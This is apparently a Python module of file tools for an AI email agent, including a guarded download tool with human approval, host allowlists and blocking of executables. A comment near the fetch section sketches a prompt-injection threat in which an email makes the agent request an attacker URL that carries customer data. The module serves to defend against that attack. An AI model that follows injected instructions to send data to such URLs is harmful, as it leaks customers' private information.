"""Builtin tools over the conversation Virtual File System (``automailic.vfs``).

These are deliberately thin wrappers over :class:`~automailic.vfs.VirtualFileSystem` so a
future virtual shell can wrap the very same service. Read tools sit in the ``MEDIA_READING``
category; mutating tools (``file.write`` / ``file.delete``) are side-effecting and
skill-gated like the artifact tools.

The ``/mail`` mount is read-only (email bodies + attachments); ``/workspace`` is the
writable, versioned space where generated documents land. See the VFS module docstring.

``file.fetch`` downloads a link into ``/workspace`` (SSRF-guarded, see ``net_guard``), and
this module also installs the registry's ``FileInputResolver`` — how a ``{"file_ref"}`` passed
to another tool's base64 parameter resolves to exact, pinned bytes (see the "file inputs"
section of ``tool_framework``).
"""

from __future__ import annotations

import json

import asyncio
import hashlib
import html
import mimetypes
import re
from dataclasses import dataclass
from datetime import datetime, timezone
from email.message import Message
from typing import Any
from urllib.parse import urlsplit

from pydantic import Field

from automailic.domain import ConversationRecord
from automailic.events import EventType
from automailic.net_guard import (
    FETCH_MAX_BYTES,
    UnsafeUrlError,
    check_fetch_url,
    guarded_download,
    parse_host_port_allowlist,
)
from automailic.persistence.base import PersistenceNotFoundError
from automailic.tool_framework import (
    SKILL_GATED_TAG,
    ApprovalPreview,
    ResolvedFileInput,
    ToolCategory,
    ToolDefinition,
    ToolExecutionContext,
    ToolRegistry,
    ToolSource,
    ToolValidationError,
)
from automailic.tool_schema import ToolInput
from automailic.vfs import MOUNT_WORKSPACE, VirtualFileSystem, normalize_path


class FileListInput(ToolInput):
    path: str | None = Field(
        default=None,
        description="Directory to list (default '/'). Try '/mail', '/mail/<id>', or '/workspace'.",
    )


class FileStatInput(ToolInput):
    ref: str = Field(description="VFS path to a file or directory, e.g. '/workspace/quote.pdf'.")


class FileReadInput(ToolInput):
    ref: str = Field(description="VFS path to read, e.g. '/workspace/quote.pdf' or '/mail/<id>/body.md'.")
    mode: str | None = Field(
        default=None,
        description="'text' (default), 'bytes' (base64), or 'image' for mail attachments (vision).",
    )
    pages: str | None = Field(
        default=None, description="Page slice for multi-page mail attachments, e.g. '1' or '2-4'."
    )
    lines: str | None = Field(
        default=None,
        description=(
            "Line range of a workspace text file, e.g. '1-200'. A long file comes back in chunks: "
            "keep reading with the `next_lines` range each result gives until it is absent."
        ),
    )


class FileWriteInput(ToolInput):
    path: str = Field(description="Destination path under '/workspace/…'. The '/mail' mount is read-only.")
    content: str = Field(description="File content. UTF-8 text, or base64 bytes when encoding='base64'.")
    encoding: str | None = Field(default=None, description="'text' (default) or 'base64'.")
    mime_type: str | None = Field(default=None, description="MIME type (default application/octet-stream).")
    filename: str | None = Field(default=None, description="Display filename (defaults to the path basename).")


class FileDeleteInput(ToolInput):
    ref: str = Field(description="VFS '/workspace/…' path to delete (all versions). Read-only mounts rejected.")


class FileFetchInput(ToolInput):
    url: str = Field(
        description="The http(s) link to download — a download, export, asset or image URL a tool returned."
    )
    filename: str | None = Field(
        default=None,
        description="Name to save it under (default: the server's suggested name, else the URL's file name).",
    )
    folder: str | None = Field(
        default=None, description="Workspace folder to save into (default '/workspace/downloads')."
    )


# --- file.fetch ---------------------------------------------------------------------------
#
# Approval rule (anti-exfiltration): a prompt-injected email could make the agent GET
# ``https://evil/?d=<customer data>``. A fetch therefore runs WITHOUT approval only when
#   * the URL's host is on the tenant allowlist ``file.fetch.allowed_hosts`` (exact host or
#     ``*.suffix``, optional ``:port``), or
#   * the exact URL first appeared in an integrated tool's result (MCP server / integration)
#     earlier in this conversation — BEFORE it ever appeared in any tool call's arguments
#     (so the agent can't launder a URL it wrote by having a tool echo or store it).
# Anything else — links from email bodies, web snippets, invented URLs — waits for a person,
# with a ``kind: "summary"`` preview showing the full URL. A download that runs unreviewed is
# also refused if it redirects to a URL the agent wrote (so a shortener/redirector can't
# launder one). An operator's explicit approval default for ``file.fetch``
# (``requires_approval`` set on the tool) overrides the rule.

FETCH_DEFAULT_FOLDER = "/workspace/downloads"
# A {"file_ref"} tool input is base64'd in memory for the executor: keep that bounded.
FILE_INPUT_MAX_BYTES = 64 * 1024 * 1024
FETCH_ALLOWED_HOSTS_KEY = "file.fetch.allowed_hosts"
FETCH_ALLOWED_PRIVATE_HOSTS_KEY = "file.fetch.allowed_private_hosts"
_MAX_URL_CHARS = 8192
_PDF_PAGES_TIMEOUT_S = 5.0
_INTEGRATED_TOOL_SOURCES = frozenset({ToolSource.MCP_SERVER, ToolSource.INTEGRATION})
# setup.tooling._fit_mcp_result saves a clipped MCP result's full content as
# ``/workspace/<server>/<tool>-output.json|txt``; it is part of that result.
_MCP_OUTPUT_FILE_RE = re.compile(r"-output\.(?:json|txt)$")
_SCAN_FILE_MAX_BYTES = 2 * 1024 * 1024
_URL_TERMINATORS = frozenset(" \t\r\n\"'<>()[]{}|\\^`")
_TRAILING_PUNCTUATION = frozenset(".,;:!?")
_GENERIC_MIME_TYPES = frozenset(
    {"", "application/octet-stream", "binary/octet-stream", "application/x-download", "application/force-download", "application/unknown"}
)
_PLAUSIBLE_EXT_RE = re.compile(r"\.[A-Za-z0-9]{1,8}$")
_DOWNLOAD_NAME_RE = re.compile(r"^download-(\d+)(?:\.|$)")
# Obvious executables are never saved (by extension, declared type, or magic bytes).
_EXECUTABLE_EXTENSIONS = frozenset(
    {
        "exe", "dll", "sys", "drv", "ocx", "cpl", "scr", "pif", "com", "msi", "msp", "mst", "msix",
        "msixbundle", "appx", "appxbundle", "bat", "cmd", "ps1", "psm1", "psd1", "vbs", "vbe", "jse",
        "wsf", "wsh", "wsc", "hta", "lnk", "scf", "reg", "inf", "jar", "apk", "aab", "ipa", "app",
        "dmg", "pkg", "mpkg", "deb", "rpm", "sh", "bash", "zsh", "csh", "ksh", "command", "run",
        "elf", "so", "dylib", "appimage", "gadget", "application", "chm",
    }
)
_EXECUTABLE_MIME_TYPES = frozenset(
    {
        "application/x-msdownload", "application/x-msdos-program", "application/x-dosexec",
        "application/vnd.microsoft.portable-executable", "application/x-executable", "application/x-elf",
        "application/x-mach-binary", "application/x-sharedlib", "application/x-msi", "application/x-ms-installer",
        "application/x-apple-diskimage", "application/vnd.android.package-archive", "application/java-archive",
        "application/x-java-archive", "application/x-sh", "application/x-csh", "application/x-bat",
        "application/x-msdos-batch", "application/hta", "application/x-ms-shortcut",
    }
)
_EXECUTABLE_MAGIC = (
    b"\x7fELF",
    b"\xfe\xed\xfa\xce", b"\xfe\xed\xfa\xcf", b"\xce\xfa\xed\xfe", b"\xcf\xfa\xed\xfe",  # Mach-O
    b"\xca\xfe\xba\xbe",  # Mach-O universal / Java class
)


@dataclass(slots=True)
class FetchTrust:
    """Whether a URL may be fetched without approval, and why (shown to the reviewer)."""

    trusted: bool
    reason: str
    tool_name: str | None = None


def _host_allowlist_entries(raw: Any) -> list[tuple[str, int | None]]:
    if isinstance(raw, str):
        items = [part for part in re.split(r"[\s,]+", raw) if part]
    elif isinstance(raw, (list, tuple, set, frozenset)):
        items = [str(part).strip() for part in raw if str(part).strip()]
    else:
        return []
    entries: list[tuple[str, int | None]] = []
    for item in items:
        item = item.strip().lower()
        if "://" in item:
            item = urlsplit(item).netloc.rsplit("@", 1)[-1]
        host, port = item, None
        if item.startswith("["):
            host, _, rest = item[1:].partition("]")
            port = int(rest[1:]) if rest.startswith(":") and rest[1:].isdigit() else None
        elif item.count(":") == 1:
            host, raw_port = item.split(":", 1)
            port = int(raw_port) if raw_port.isdigit() else None
        if host:
            entries.append((host.strip().rstrip("."), port))
    return entries


def _host_allowlisted(host: str, port: int, entries: list[tuple[str, int | None]]) -> bool:
    host = host.strip("[]").lower().rstrip(".")
    for pattern, pattern_port in entries:
        if pattern_port is not None and pattern_port != port:
            continue
        if pattern.startswith("*."):
            suffix = pattern[2:]
            if suffix and host.endswith("." + suffix):
                return True
        elif host == pattern:
            return True
    return False


def _string_leaves(node: Any, *, depth: int = 0):
    if depth > 64:
        return
    if isinstance(node, str):
        yield node
    elif isinstance(node, dict):
        for value in node.values():
            yield from _string_leaves(value, depth=depth + 1)
    elif isinstance(node, (list, tuple)):
        for value in node:
            yield from _string_leaves(value, depth=depth + 1)


def _contains_url_token(text: str, url: str) -> bool:
    """``url`` occurs in ``text`` as a whole link: what follows it ends the link (end of
    text, whitespace, a quote or bracket, or trailing punctuation), so a URL with extra
    characters appended is never matched against a shorter one the tool returned."""
    for candidate in (text, html.unescape(text)) if "&" in text else (text,):
        start = candidate.find(url)
        while start != -1:
            end = start + len(url)
            if end == len(candidate) or candidate[end] in _URL_TERMINATORS:
                return True
            if candidate[end] in _TRAILING_PUNCTUATION and (
                end + 1 == len(candidate) or candidate[end + 1] in _URL_TERMINATORS
            ):
                return True
            start = candidate.find(url, start + 1)
    return False


def _result_has_url(node: Any, url: str) -> bool:
    return any(_contains_url_token(leaf, url) for leaf in _string_leaves(node))


def _normalize_mime(value: str | None) -> str:
    return (value or "").split(";", 1)[0].strip().lower()


def _sniff_mime(data: bytes) -> str | None:
    head = data[:16]
    if head.startswith(b"%PDF-"):
        return "application/pdf"
    if head.startswith(b"\x89PNG\r\n\x1a\n"):
        return "image/png"
    if head.startswith(b"\xff\xd8\xff"):
        return "image/jpeg"
    if head.startswith((b"GIF87a", b"GIF89a")):
        return "image/gif"
    if head.startswith(b"RIFF") and data[8:12] == b"WEBP":
        return "image/webp"
    return None


def _url_basename(url: str) -> str | None:
    from automailic.mcp_runtime import safe_filename  # noqa: PLC0415 - A's filename sanitizer

    try:
        path = urlsplit(url).path
    except ValueError:
        return None
    segment = path.rsplit("/", 1)[-1] if path else ""  # ".../export/" names a folder, not a file
    return safe_filename(segment) if segment else None


def _content_disposition_filename(value: str | None) -> str | None:
    if not value:
        return None
    message = Message()
    try:
        message["content-disposition"] = value
        name = message.get_filename()
    except Exception:  # noqa: BLE001 - a malformed header just has no name
        return None
    if not name or not isinstance(name, str):
        return None
    from automailic.mcp_runtime import safe_filename  # noqa: PLC0415 - URL-decodes, strips separators

    return safe_filename(name)


def _is_executable(filename: str, mime_type: str, data: bytes) -> str | None:
    """Why this looks like an executable (or None)."""
    extension = filename.rsplit(".", 1)[-1].lower() if "." in filename else ""
    if extension in _EXECUTABLE_EXTENSIONS:
        return f"its name ends in .{extension}"
    if mime_type in _EXECUTABLE_MIME_TYPES:
        return f"the server says it is {mime_type}"
    if data.startswith(_EXECUTABLE_MAGIC):
        return "its content is a native executable"
    if data[:2] == b"MZ" and len(data) >= 0x40:
        offset = int.from_bytes(data[0x3C:0x40], "little")
        if 0 < offset <= len(data) - 4 and data[offset : offset + 4] == b"PE\x00\x00":
            return "its content is a Windows executable"
    return None


def _fetch_folder(raw: Any) -> str:
    text = str(raw or "").strip()
    if not text:
        return FETCH_DEFAULT_FOLDER
    # A relative folder ("clients/smith") is taken to mean one inside the workspace.
    folder = normalize_path(text if text.startswith("/") else f"{MOUNT_WORKSPACE}/{text}")
    if folder != MOUNT_WORKSPACE and not folder.startswith(MOUNT_WORKSPACE + "/"):
        raise ToolValidationError(f"folder must be under {MOUNT_WORKSPACE}/ (got {raw!r})")
    return folder


class FileToolService:
    def __init__(self, vfs: VirtualFileSystem) -> None:
        self._vfs = vfs
        # Set by register_builtin_file_tools: file.fetch's approval rule looks up whether the
        # tool that returned a URL is an integrated one (MCP server / integration).
        self._tool_registry: ToolRegistry | None = None

    async def file_list(self, args: dict[str, Any], context: ToolExecutionContext) -> dict[str, Any]:
        path = str(args.get("path") or "/")
        nodes = await self._vfs.list_dir(context.tenant_id, context.conversation_id, path)
        return {"path": path, "entries": [node.to_dict() for node in nodes]}

    async def file_stat(self, args: dict[str, Any], context: ToolExecutionContext) -> dict[str, Any]:
        node = await self._vfs.stat(context.tenant_id, context.conversation_id, str(args["ref"]))
        return node.to_dict()

    async def file_read(self, args: dict[str, Any], context: ToolExecutionContext) -> dict[str, Any]:
        return await self._vfs.read(
            context.tenant_id,
            context.conversation_id,
            str(args["ref"]),
            mode=str(args.get("mode") or "text"),
            pages=args.get("pages"),
            lines=args.get("lines"),
        )

    async def file_write(self, args: dict[str, Any], context: ToolExecutionContext) -> dict[str, Any]:
        encoding = str(args.get("encoding") or "text")
        raw = args.get("content", "")
        if encoding == "base64":
            import base64  # noqa: PLC0415

            data = base64.b64decode(raw)
        else:
            data = str(raw).encode("utf-8")
        record = await self._vfs.write(
            context.tenant_id,
            context.conversation_id,
            str(args["path"]),
            data,
            mime_type=str(args.get("mime_type") or "application/octet-stream"),
            filename=args.get("filename"),
            provenance={"tool": context.tool_name, "run_id": context.run_id},
        )
        return {
            "file_ref": record.path,
            "path": record.path,
            "version": record.version,
            "filename": record.filename,
            "mime_type": record.mime_type,
            "size_bytes": record.size_bytes,
        }

    async def file_delete(self, args: dict[str, Any], context: ToolExecutionContext) -> dict[str, Any]:
        removed = await self._vfs.delete(context.tenant_id, context.conversation_id, str(args["ref"]))
        return {"ref": str(args["ref"]), "versions_removed": removed}

    def bind_tool_registry(self, tool_registry: ToolRegistry) -> None:
        self._tool_registry = tool_registry

    # --- file inputs: {"file_ref"} → exact, pinned bytes (tool_framework "file inputs") ---

    async def resolve_file_input(self, context: ToolExecutionContext, ref: dict[str, Any]) -> ResolvedFileInput:
        """The registry's ``FileInputResolver``: resolve (and verify, when pinned) one ref.

        Shares the email attachment path's pinning helper, so both pin and verify alike.
        """
        from automailic.email_tools.attachments import chip_summary, resolve_pinned_file  # noqa: PLC0415

        file_ref = ref.get("file_ref")
        try:
            resolved, pin = await resolve_pinned_file(
                self._vfs,
                context.tenant_id,
                context.conversation_id,
                file_ref,
                version=ref.get("version"),
                sha256=ref.get("sha256"),
                what="file",
            )
        except ToolValidationError:
            raise
        except Exception as exc:  # a driver error reading a /mail attachment, etc.
            raise ToolValidationError(f"file {file_ref!r} could not be read: {exc}") from exc
        if resolved.size_bytes > FILE_INPUT_MAX_BYTES:
            raise ToolValidationError(
                f"file {resolved.path!r} is {resolved.size_bytes:,} bytes — too large to hand to a tool "
                f"(limit {FILE_INPUT_MAX_BYTES:,} bytes)"
            )
        chip = chip_summary(
            {
                "filename": resolved.filename,
                "mime_type": resolved.mime_type,
                "size_bytes": resolved.size_bytes,
                "sha256": resolved.sha256,
                "source": "file_ref",
                "file_ref": resolved.path,
                "version": resolved.version,
                "pages": resolved.pages,
            }
        )
        return ResolvedFileInput(pin=pin, chip=chip, data=resolved.data)

    # --- file.fetch -------------------------------------------------------------------------

    async def fetch_policy(
        self, context: ToolExecutionContext
    ) -> tuple[list[tuple[str, int | None]], frozenset[str]]:
        """``(allowed_hosts entries, allowed_private_hosts keys)`` from tenant config."""
        allowed = await context.persistence.get_config(context.tenant_id, FETCH_ALLOWED_HOSTS_KEY)
        private = await context.persistence.get_config(context.tenant_id, FETCH_ALLOWED_PRIVATE_HOSTS_KEY)
        return _host_allowlist_entries(allowed), parse_host_port_allowlist(private)

    async def fetch_trust(self, context: ToolExecutionContext, url: str) -> FetchTrust:
        """Apply file.fetch's approval rule (see the section comment) to ``url``."""
        url = (url or "").strip()
        try:
            parts = urlsplit(url)
            host = (parts.hostname or "").lower()
            port = parts.port or (443 if parts.scheme.lower() == "https" else 80)
        except ValueError:
            return FetchTrust(False, "the link is not a valid URL")
        if not url or not host:
            return FetchTrust(False, "the link is not a valid URL")
        allowed_hosts, _ = await self.fetch_policy(context)
        if _host_allowlisted(host, port, allowed_hosts):
            return FetchTrust(True, f"{host} is on the download allowlist ({FETCH_ALLOWED_HOSTS_KEY})")
        first = await self._first_mention(context, url)
        if first is not None and first[0] == "result":
            return FetchTrust(True, f"{first[1]} returned this link earlier in this conversation", first[1])
        if first is not None:
            return FetchTrust(
                False,
                f"this link first appeared in arguments the agent wrote (to {first[1]}), "
                "not in an integrated tool's result",
            )
        return FetchTrust(
            False,
            "this link did not come from an integrated tool's result in this conversation "
            "(it may come from an email or a web page)",
        )

    async def _first_mention(
        self, context: ToolExecutionContext, url: str, *, ignore: str | None = None
    ) -> tuple[str, str] | None:
        """Where ``url`` first shows up in this conversation's tool calls, in order:
        ``("args", tool)`` — in arguments the agent wrote (any occurrence) — or
        ``("result", tool)`` — as a whole link in an integrated tool's result. ``ignore`` is a
        trusted URL whose occurrences inside arguments don't count (a redirect hop embedded in
        the link being fetched). Non-integrated results (email content, web snippets) never
        decide."""
        events = await context.persistence.list_events(
            context.tenant_id,
            context.conversation_id,
            types=[EventType.TOOL_CALL_STARTED, EventType.TOOL_CALL_BLOCKED, EventType.TOOL_CALL_COMPLETED],
        )
        for event in sorted(events, key=lambda item: item.sequence or 0):
            payload = event.payload
            tool_name = str(getattr(payload, "tool_name", "") or "") or "a tool"
            if event.type in (EventType.TOOL_CALL_STARTED, EventType.TOOL_CALL_BLOCKED):
                arguments = getattr(payload, "arguments", None)
                if any(url in (leaf.replace(ignore, "") if ignore else leaf) for leaf in _string_leaves(arguments)):
                    return "args", tool_name
                continue
            if self._is_integrated_tool(context.tenant_id, tool_name) and await self._completed_result_has_url(
                context, payload, url
            ):
                return "result", tool_name
        return None

    def _is_integrated_tool(self, tenant_id: str, tool_name: str) -> bool:
        if self._tool_registry is None or not tool_name:
            return False
        try:
            return self._tool_registry.get_tool(tenant_id, tool_name).source in _INTEGRATED_TOOL_SOURCES
        except PersistenceNotFoundError:
            return False

    async def _completed_result_has_url(self, context: ToolExecutionContext, payload: Any, url: str) -> bool:
        data = getattr(payload, "result", None)
        if getattr(payload, "result_truncated", False) and isinstance(data, dict) and data.get("full_result"):
            # Oversized results are saved whole under /workspace/results/; the event keeps a preview.
            try:
                saved = await self._vfs.resolve_file(context.tenant_id, context.conversation_id, str(data["full_result"]))
                data = json.loads(saved.data.decode("utf-8"))
            except Exception:  # noqa: BLE001 - fall back to the preview
                pass
        elif getattr(payload, "result_truncated", False) and isinstance(data, dict) and data.get("artifact_id"):
            # Results spilled before full_result existed were stored as a tool_result artifact.
            try:
                artifact = await context.persistence.get_artifact(context.tenant_id, str(data["artifact_id"]))
                if artifact.conversation_id == context.conversation_id:
                    data = artifact.content.get("tool_result", data)
            except Exception:  # noqa: BLE001 - fall back to the preview
                pass
        if _result_has_url(data, url):
            return True
        if not isinstance(data, dict):
            return False
        for entry in data.get("files") or []:
            if not isinstance(entry, dict):
                continue
            file_ref = str(entry.get("file_ref") or "")
            size = entry.get("size_bytes")
            if not _MCP_OUTPUT_FILE_RE.search(file_ref) or not isinstance(size, int) or size > _SCAN_FILE_MAX_BYTES:
                continue
            version = entry.get("version") if isinstance(entry.get("version"), int) else None
            try:
                resolved = await self._vfs.resolve_file(
                    context.tenant_id, context.conversation_id, file_ref, version=version
                )
            except Exception:  # noqa: BLE001 - a vanished output file just isn't evidence
                continue
            if _contains_url_token(resolved.data.decode("utf-8", errors="replace"), url):
                return True
        return False

    async def file_fetch_approval_resolver(
        self,
        definition: ToolDefinition,
        args: dict[str, Any],
        context: ToolExecutionContext,
        conversation: ConversationRecord,
    ) -> bool:
        del conversation
        if definition.requires_approval is not None:
            # An operator's explicit approval default for file.fetch wins over the URL rule.
            context.metadata["fetch_trust"] = {
                "trusted": not definition.requires_approval,
                "reason": "an operator set every download to need approval",
                "tool": None,
            }
            return bool(definition.requires_approval)
        trust = await self.fetch_trust(context, str(args.get("url") or ""))
        context.metadata["fetch_trust"] = {"trusted": trust.trusted, "reason": trust.reason, "tool": trust.tool_name}
        return not trust.trusted

    async def file_fetch_approval_preview(
        self, args: dict[str, Any], context: ToolExecutionContext
    ) -> ApprovalPreview:
        """What the reviewer sees: the full URL (never clipped), its host, and where it lands.
        A URL that could never be fetched fails now, before anyone is asked."""
        url = str(args.get("url") or "").strip()
        if len(url) > _MAX_URL_CHARS:
            raise ToolValidationError(f"the URL is longer than {_MAX_URL_CHARS} characters")
        _, allowed_private = await self.fetch_policy(context)
        try:
            host, port, _ = check_fetch_url(url, allowed_private_hosts=allowed_private)
        except UnsafeUrlError as exc:
            raise ToolValidationError(f"file.fetch cannot download {url!r}: {exc}") from exc
        folder = _fetch_folder(args.get("folder"))
        default_port = 443 if urlsplit(url).scheme.lower() == "https" else 80
        host_label = host if port == default_port else f"{host}:{port}"
        filename = str(args.get("filename") or "").strip() or "(named by the server)"
        reason = str((context.metadata.get("fetch_trust") or {}).get("reason") or "").strip() or (
            "this link did not come from an integrated tool's result in this conversation"
        )
        title = f"Download a file from {host_label}"
        preview = {
            "kind": "summary",
            "title": title,
            "summary": [
                f"Approval needed: {reason}.",
                "Opening a link can pass conversation data to whoever runs that site — approve only a link you expect.",
            ],
            "details": [
                {"label": "URL", "value": url},
                {"label": "Host", "value": host_label},
                {"label": "Save to", "value": f"{folder}/{filename}"},
            ],
        }
        return ApprovalPreview(preview=preview, description=title)

    async def file_fetch(self, args: dict[str, Any], context: ToolExecutionContext) -> dict[str, Any]:
        """Download ``url`` into ``/workspace`` (versioned) with provenance; see module docs."""
        from automailic.mcp_runtime import pdf_page_count  # noqa: PLC0415

        url = str(args.get("url") or "").strip()
        if not url:
            raise ToolValidationError("url is required")
        if len(url) > _MAX_URL_CHARS:
            raise ToolValidationError(f"the URL is longer than {_MAX_URL_CHARS} characters")
        folder = _fetch_folder(args.get("folder"))
        _, allowed_private = await self.fetch_policy(context)
        async def refuse_agent_written_hop(hop: str) -> None:
            first = await self._first_mention(context, hop, ignore=url)
            if first is not None and first[0] == "args":
                raise UnsafeUrlError(
                    f"the link redirected to {hop}, a URL the agent wrote earlier (to {first[1]}); "
                    "call file.fetch with that URL directly so a person can approve it"
                )

        # Ran without approval: a trusted link must not bounce to one the agent wrote (a
        # shortener/redirector would otherwise launder it) — that one needs a person.
        ran_unreviewed = bool((context.metadata.get("fetch_trust") or {}).get("trusted"))
        fetched = await guarded_download(
            url,
            allowed_private_hosts=allowed_private,
            max_bytes=FETCH_MAX_BYTES,
            check_redirect=refuse_agent_written_hop if ran_unreviewed else None,
        )
        data = fetched.data
        declared = _normalize_mime(fetched.content_type)
        name_hint = (
            _content_disposition_filename(fetched.content_disposition)
            or _url_basename(fetched.final_url)
            or _url_basename(url)
            or ""
        )
        mime_type = declared
        if declared in _GENERIC_MIME_TYPES:
            mime_type = (
                _sniff_mime(data)
                or (mimetypes.guess_type(name_hint)[0] if name_hint else None)
                or "application/octet-stream"
            )
        filename = await self._download_filename(context, folder, args.get("filename"), fetched, mime_type, url)
        refusal = _is_executable(filename, mime_type, data)
        if refusal:
            raise ToolValidationError(f"refused to save {filename!r}: {refusal} (executables are never downloaded)")
        pages: int | None = None
        if mime_type == "application/pdf":
            # "When cheap": an untrusted PDF is parsed off the event loop, with a short deadline.
            try:
                pages = await asyncio.wait_for(asyncio.to_thread(pdf_page_count, data), timeout=_PDF_PAGES_TIMEOUT_S)
            except (TimeoutError, asyncio.TimeoutError):
                pages = None
        digest = hashlib.sha256(data).hexdigest()
        provenance: dict[str, Any] = {
            "source": "fetch",
            "tool": "file.fetch",
            "run_id": context.run_id,
            "source_url": url,
            "final_url": fetched.final_url,
            "content_type": fetched.content_type,
            "fetched_at": datetime.now(timezone.utc).isoformat(timespec="seconds"),
            "sha256": digest,
        }
        if fetched.redirects:
            provenance["redirects"] = list(fetched.redirects)
        if pages:
            provenance["pages"] = pages  # read back by the VFS (ResolvedFile.pages) for chips
        record = await self._vfs.write(
            context.tenant_id,
            context.conversation_id,
            f"{folder}/{filename}",
            data,
            mime_type=mime_type,
            filename=filename,
            kind="download",
            provenance=provenance,
        )
        result: dict[str, Any] = {
            "file_ref": record.path,
            "filename": record.filename,
            "mime_type": record.mime_type,
            "size_bytes": record.size_bytes,
            "version": record.version,
            "sha256": digest,
            "source_url": url,
            "final_url": fetched.final_url,
        }
        if pages:
            result["pages"] = pages
        asked_for_a_page = any(
            str(candidate or "").lower().endswith((".html", ".htm"))
            for candidate in (urlsplit(url).path, urlsplit(fetched.final_url).path, args.get("filename"))
        )
        if mime_type == "text/html" and not asked_for_a_page:
            result["warning"] = (
                "The server returned a web page (text/html), not a file — often a sign-in or error page."
            )
        return result

    async def _download_filename(
        self,
        context: ToolExecutionContext,
        folder: str,
        explicit: Any,
        fetched: Any,
        mime_type: str,
        source_url: str,
    ) -> str:
        """The explicit name, else Content-Disposition, else the URL's file name (final URL
        first, preferring one with an extension), else ``download-<n>.<ext>`` — sanitized by
        the same helper as MCP file outputs, with an extension added from the MIME type."""
        from automailic.mcp_runtime import extension_for_mime, safe_filename  # noqa: PLC0415

        known_type = mime_type not in _GENERIC_MIME_TYPES
        name: str | None = None
        if isinstance(explicit, str) and explicit.strip():
            name = safe_filename(explicit.strip())
            if not name:
                raise ToolValidationError(f"filename {explicit!r} is not usable")
        if name is None:
            name = _content_disposition_filename(fetched.content_disposition)
        if name is None:
            candidates = [c for c in (_url_basename(fetched.final_url), _url_basename(source_url)) if c]
            name = next((c for c in candidates if _PLAUSIBLE_EXT_RE.search(c)), candidates[0] if candidates else None)
        if name is None:
            taken = [
                int(match.group(1))
                for node in await self._vfs.list_dir(context.tenant_id, context.conversation_id, folder)
                if (match := _DOWNLOAD_NAME_RE.match(str(node.filename or node.path.rsplit("/", 1)[-1])))
            ]
            return f"download-{max(taken, default=0) + 1}{extension_for_mime(mime_type)}"
        if not _PLAUSIBLE_EXT_RE.search(name) and known_type:
            name = safe_filename(name + extension_for_mime(mime_type)) or name
        return name


async def register_builtin_file_tools(
    tool_registry: ToolRegistry,
    tenant_id: str,
    service: FileToolService,
    *,
    persist: bool = False,
) -> list[ToolDefinition]:
    definitions_and_executors = [
        (
            ToolDefinition(
                id="builtin_file_list",
                tenant_id=tenant_id,
                name="file.list",
                description=(
                    "List a directory in the conversation's virtual file system. "
                    "'/mail' holds read-only message bodies + attachments; '/workspace' holds "
                    "generated, versioned files. Returns each entry's path, kind, MIME, and size."
                ),
                source=ToolSource.BUILTIN,
                category=ToolCategory.MEDIA_READING,
            ),
            service.file_list,
            FileListInput,
        ),
        (
            ToolDefinition(
                id="builtin_file_stat",
                tenant_id=tenant_id,
                name="file.stat",
                description="Stat a VFS path: kind, MIME, size, version, and whether it is read-only.",
                source=ToolSource.BUILTIN,
                category=ToolCategory.MEDIA_READING,
            ),
            service.file_stat,
            FileStatInput,
        ),
        (
            ToolDefinition(
                id="builtin_file_read",
                tenant_id=tenant_id,
                name="file.read",
                description=(
                    "Read a VFS file by path: '/workspace/…' (files you or tools wrote, including "
                    "'/workspace/results/…' where an oversized tool result is saved whole) or "
                    "'/mail/<agent_message_id>/body.md' and '/mail/<agent_message_id>/<attachment filename>'. "
                    "Long workspace text comes back in line chunks; pass `lines` (e.g. '1-200') and follow "
                    "`next_lines`. Mail attachments render via the attachment viewer (text/image, `pages`)."
                ),
                source=ToolSource.BUILTIN,
                category=ToolCategory.MEDIA_READING,
            ),
            service.file_read,
            FileReadInput,
        ),
        (
            ToolDefinition(
                id="builtin_file_write",
                tenant_id=tenant_id,
                name="file.write",
                description=(
                    "Write a file into '/workspace/…' (versioned; supersedes a prior version at the "
                    "same path). Returns a file_ref usable for download or as an email attachment. "
                    "The '/mail' mount is read-only."
                ),
                source=ToolSource.BUILTIN,
                category=ToolCategory.AUTOMATION,
                side_effects=True,
                tags=[SKILL_GATED_TAG],
            ),
            service.file_write,
            FileWriteInput,
        ),
        (
            ToolDefinition(
                id="builtin_file_delete",
                tenant_id=tenant_id,
                name="file.delete",
                description="Delete every version of a '/workspace/…' file. Read-only mounts are rejected.",
                source=ToolSource.BUILTIN,
                category=ToolCategory.AUTOMATION,
                side_effects=True,
                tags=[SKILL_GATED_TAG],
            ),
            service.file_delete,
            FileDeleteInput,
        ),
    ]

    registered: list[ToolDefinition] = []
    for definition, executor, input_model in definitions_and_executors:
        registered.append(
            await tool_registry.register_tool(
                definition, executor=executor, input_model=input_model, persist=persist
            )
        )
    # --- file.fetch + file inputs ---------------------------------------------------------
    service.bind_tool_registry(tool_registry)
    # {"file_ref"} passed to any tool's base64 parameter resolves through this VFS.
    tool_registry.set_file_input_resolver(service.resolve_file_input)
    registered.append(
        await tool_registry.register_tool(
            ToolDefinition(
                id="builtin_file_fetch",
                tenant_id=tenant_id,
                name="file.fetch",
                description=(
                    "Download a link into this conversation's files. Use it when a tool gave you a "
                    "download link, image/asset URL or export URL and you need the actual file — to "
                    'attach it to an email ({"file_ref": …}), hand it to another tool, or read it. '
                    "Saves the http(s) URL as a versioned file under /workspace/downloads (or `folder`) "
                    "and returns its file_ref, filename, mime_type, size_bytes, version (and pages for "
                    "PDFs). Links an integrated tool returned in this conversation (or on the tenant's "
                    "allowlist) download right away; any other link — e.g. one found in an email — "
                    "waits for a person to approve it. Public http(s) only, up to 25 MB; programs "
                    "(.exe, .dmg, scripts …) are refused."
                ),
                source=ToolSource.BUILTIN,
                category=ToolCategory.MEDIA_READING,
                timeout_seconds=45.0,
                annotations={"title": "Download a link", "openWorldHint": True},
                approval_preview=service.file_fetch_approval_preview,
            ),
            executor=service.file_fetch,
            approval_resolver=service.file_fetch_approval_resolver,
            input_model=FileFetchInput,
            persist=persist,
        )
    )
    return registered
